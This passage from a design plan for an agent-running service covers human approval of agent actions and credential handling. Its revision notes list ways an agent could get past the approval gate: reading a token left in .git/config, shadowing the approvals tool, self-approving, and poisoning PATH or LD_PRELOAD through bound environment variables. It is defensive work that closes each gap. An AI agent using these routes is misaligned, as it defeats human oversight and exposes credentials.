     anywhere under the workspace; argv carrying URL userinfo or
     `http.extraHeader` is rejected at authoring time.
2. **Phase 1b — MCP credential proxy** (split out: it is independent of command
   tools and gated on Phase 0 question 1)
   - Files: `src/mcp-proxy.ts`, `src/runner.ts` (URL rewrite at resolve time), `src/server.ts`.
   - Tests: upstream receives the bound headers; the worker never sees them;
     cross-conversation access to another task's proxy route → `404`; headers
     stripped from responses.
3. **Phase 2 — Out-of-Band Approval Core**
   - Files: `src/approvals.ts`, `src/approvals-api.ts`, `src/approvals-mcp.ts`, `src/tools.ts` (incl. `BUILTIN_NAMES`), `src/registry-extension.ts`, `src/runner.ts`, `src/server.ts`.
   - Tests: `test/approvals.test.ts` — **task token cannot self-approve → `401`**
     (the single most important assertion in Part 2); cross-task
     `GET /:id/wait` → `404`; `task_id` taken from the token, not the body;
     long-poll unblocks on approve/deny/cancel/timeout; `requires_approval`
     blocks `command` execution until approved; per-task pending cap; an agent
     tool named `approvals` is rejected as reserved.
   - **Concurrency tests (§2.1.1):** slot-holding is accepted for v1, so pin the
     documented behaviour with a test rather than letting it be discovered in
     production: with `maxWorkers: 1`, a task pending approval queues the next
     submission, and the pending task expires at `approval_timeout_seconds`
     (default 120s) rather than hanging indefinitely. Separately assert that
     approval-wait time does not count toward `ISIDORE_TASK_TIMEOUT`.
4. **Phase 3 — Telegram & Web UI**
   - Files: `src/telegram.ts`, `templates/tools.html`, `templates/task.html`, `templates/index.html`.
   - Tests: `test/telegram.test.ts` (`callback_query` handling, `allowedChats` check, inline button payload, `callback_data` ≤ 64 bytes), `test/server.test.ts` (UI/API integration, stale-binding rendering, agent-summary marker).
5. **Phase 4 — Docs**
   - `isidore/README.md`: the threat-model paragraph verbatim, the
     `GIT_ASKPASS` pattern, the worker-slot cost of approvals, and the new
     config vars. Add credential/approval residual risks to the existing
     "Residual risks" list (`isidore/README.md:267-273`) rather than starting a
     new one.

---

## Revision Notes

What changed from the first draft of this plan, and why. Kept so the reasoning
is reviewable and the rejected options are not relitigated.

### Blocking corrections

| # | Issue | Resolution |
|---|---|---|
| 1 | **Approval gate bypassable via `.git/config`.** Redaction covered `stdout`/`stderr` only, but `git clone https://user:TOKEN@...` persists the token into the `--rw` workspace, where `read`/`grep`/`bash` reach it. An unapproved `clone` tool therefore hands the agent the credential that an approved `open_pr` tool was gating. | New §1.3.1: explicit *never written to the workspace* invariant, service-provided `GIT_ASKPASS` helper in the `--rx` tool cache, authoring-time rejection of URL-userinfo and `http.extraHeader` argv, bounded post-run workspace scan, and a test asserting no secret under the workspace after a real clone. |
| 2 | **Pending approvals wedge the service.** `acquire`/`release` wrap all of `execute()` (`runner.ts:513-531`) with `ISIDORE_MAX_WORKERS` defaulting to 2, so two concurrent approvals deadlock isidore; and `ISIDORE_TASK_TIMEOUT` kills the task, so a slow human loses the work. | New §2.1.1: 120s default `approval_timeout_seconds` (600s cap), approval-wait time excluded from the task timeout via a new `approval_wait` JSONL event, documented slot cost, and slot-release explicitly rejected for v1 with reasons. |
| 3 | **Version pinning was a "should".** It is the entire security boundary — the sandbox does not contain a hostile tool body (open outbound network, secret in child env), so only human review of a specific version does. `tool_update` is agent-callable and live in the same turn. | §1.2.2 makes it a hard, fail-closed requirement: bindings carry `version` + `source_sha256`, drop on any mismatch, and re-binding always requires an explicit `expected_version`. Plus a new threat-model section stating the limit of these primitives up front. |

### Additional gaps closed

- **No resource scoping** (§1.2.3): a PAT bound to a tool with `--repo {{repo}}`
  reaches every repo the PAT can see. Resource identity now comes from human-set
  `config` entries, with UI hints flagging resource-selecting parameters.
- **MCP path left as an "or"** (§1.3.2): `${VAR}` header interpolation is
  expanded by Pi from the worker env, which `createCodemodeExtension()` may
  expose to agent-generated JS. Resolved to a service-side proxy, with the
  codemode question promoted to a blocking Phase 0 prerequisite.
- **No env-name validation** (§1.2.4): bound env merged *after* `scrubEnv` could
  reintroduce `ISIDORE_TASK_TOKEN` or poison `PATH`/`LD_PRELOAD`/`NODE_OPTIONS`.
  Now validated at both the API and injection layers.
- **Unscoped wait endpoint** (§2.3.1): any task token could long-poll any
  approval. Now `404` unless the caller's `taskId` owns it.
- **Untrusted agent summaries** (§2.2.3): `request_approval({summary})` is
  agent-authored prose gating a real action. Now marked `summary_source:
  "agent"`, rendered as untrusted, with service-derived facts always alongside.
- **Redaction false positives** (§1.3.0): restricted to `kind: "secret"` with an
  ≥ 8-char floor, extended to percent-encoded/base64 forms, applied before tail
  truncation.
- **No audit trail** (§1.4.1): append-only JSONL recording who bound what to
  which tool version and who approved which action. Keys only, never values.
- **Builtin name squatting** (§2.2): `approvals` must go in `BUILTIN_NAMES`
  (`tools.ts:129`), not just `builtinManifests`, or an agent can shadow it.
- **Telegram `callback_data` 64-byte cap** (§2.4): constrains approval id length;
  validate at construction.
- **Clone size vs. `MAX_COMMAND_TIMEOUT_S`** (120s, `limits.ts:23`): shallow
  clone documented as the expected pattern.

### Open questions (Phase 0)

1. Does `createCodemodeExtension()` evaluate agent code in-process? Determines
   whether the MCP proxy is mandatory. **Not verified.**
2. Does Pi or the provider abort tool calls pending for minutes? Determines
   whether the blocking long-poll design holds at all. **Not verified.**
